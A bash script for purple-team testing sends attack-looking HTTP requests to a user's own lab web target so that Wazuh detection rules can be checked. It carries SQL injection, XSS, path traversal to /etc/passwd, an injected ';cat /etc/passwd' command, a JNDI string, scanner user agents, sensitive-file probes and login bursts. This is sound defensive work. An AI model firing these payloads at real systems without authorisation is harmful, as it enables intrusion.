#!/usr/bin/env bash
# attack_simulation.sh: send harmless, attack-LOOKING requests to YOUR OWN lab web target,
# so you can check which Wazuh detections fire (purple-team testing).
#
#   ./scripts/attack_simulation.sh --target http://<lab-web-ip> --i-own-this-target
#
# ONLY use this against a machine you own. The payloads are plain strings in URLs; nothing here
# exploits anything, and the Log4Shell test points at ".invalid", a domain that can never resolve.
set -u

TARGET=""; DELAY="0.4"; OWN=0

usage() {
  cat << 'U'
Usage: attack_simulation.sh --target http://HOST[:PORT] --i-own-this-target [--delay SECONDS]
  --target               base URL of YOUR lab web target (no path)
  --i-own-this-target    required: confirms you own or are authorised to test the target
  --delay                pause between requests (default 0.4)
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    --target) TARGET="${2:-}"; shift 2 ;;
    --delay) DELAY="${2:-0.4}"; shift 2 ;;
    --i-own-this-target) OWN=1; shift ;;
    -h|--help) usage; exit 0 ;;
    *) echo "Unknown option: $1"; usage; exit 1 ;;
  esac
done

[[ "$TARGET" =~ ^https?://[A-Za-z0-9._:-]+/?$ ]] || { echo "Error: --target must look like http://1.2.3.4 (no path)."; usage; exit 1; }
[[ "$DELAY" =~ ^[0-9]+(\.[0-9]+)?$ ]] || { echo "Error: --delay must be a number."; exit 1; }
[ "$OWN" -eq 1 ] || { echo "Refusing to run: add --i-own-this-target to confirm you are allowed to test this target."; exit 1; }
TARGET="${TARGET%/}"

echo "Testing ${TARGET}  (only run this against your own lab!)"
echo

hit() {  # label, expected rule, method, path, [extra curl args]
  local label="$1" expect="$2" method="$3" path="$4"; shift 4
  local code
  code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 --path-as-is -X "$method" "$@" "${TARGET}${path}") || code="ERR"
  printf '%-36s HTTP %-4s expect rule: %s\n' "$label" "$code" "$expect"
  sleep "$DELAY"
}

hit "baseline: home page"            "none"   GET "/"
hit "SQLi: quote OR 1=1"             "100110" GET "/rest/products/search?q=%27%20OR%201%3D1--"
hit "SQLi: UNION SELECT"             "100110" GET "/rest/products/search?q=x%27%20UNION%20SELECT%20null--"
hit "SQLi: time-based sleep()"       "100110" GET "/rest/products/search?q=1%3BSELECT%20sleep(5)"
hit "XSS: script tag"                "100111" GET "/rest/products/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
hit "XSS: onerror handler"           "100111" GET "/rest/products/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
hit "path traversal: /etc/passwd"    "100112" GET "/ftp/..%2f..%2f..%2fetc%2fpasswd"
hit "command injection: ;cat"        "100115" GET "/?cmd=%3Bcat%20%2Fetc%2Fpasswd"
hit "Log4Shell-style JNDI string"    "100116" GET "/?x=%24%7Bjndi%3Aldap%3A%2F%2Flab.invalid%2Fa%7D"
hit "scanner user-agent: sqlmap"     "100113" GET "/" -A "sqlmap/1.7.2#stable (https://sqlmap.org)"
hit "scanner user-agent: nikto"      "100113" GET "/" -A "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:001)"
hit "sensitive file: /.env"          "100114" GET "/.env"
hit "sensitive file: /.git/config"   "100114" GET "/.git/config"
hit "admin probe: /wp-login.php"     "100114" GET "/wp-login.php"
hit "admin probe: /phpmyadmin/"      "100114" GET "/phpmyadmin/"

echo
echo "Burst 1/2: 20 requests to pages that do not exist (expect rule 100121)"
for i in $(seq 1 20); do
  curl -s -o /dev/null --max-time 10 "${TARGET}/probe-$i-$RANDOM" || true
  sleep 0.1
done

echo "Burst 2/2: 12 failed logins (expect rule 100126)"
for i in $(seq 1 12); do
  curl -s -o /dev/null --max-time 10 -X POST -H "Content-Type: application/json" \
    -d '{"email":"nobody@lab.invalid","password":"wrong-password"}' "${TARGET}/rest/user/login" || true
  sleep 0.2
done

echo
echo "Done. Now open the Wazuh dashboard, go to Threat Hunting (Security events) and filter:  rule.id: 1001*"
echo "Fill in templates/detection-coverage-matrix.md with what fired and what did not."
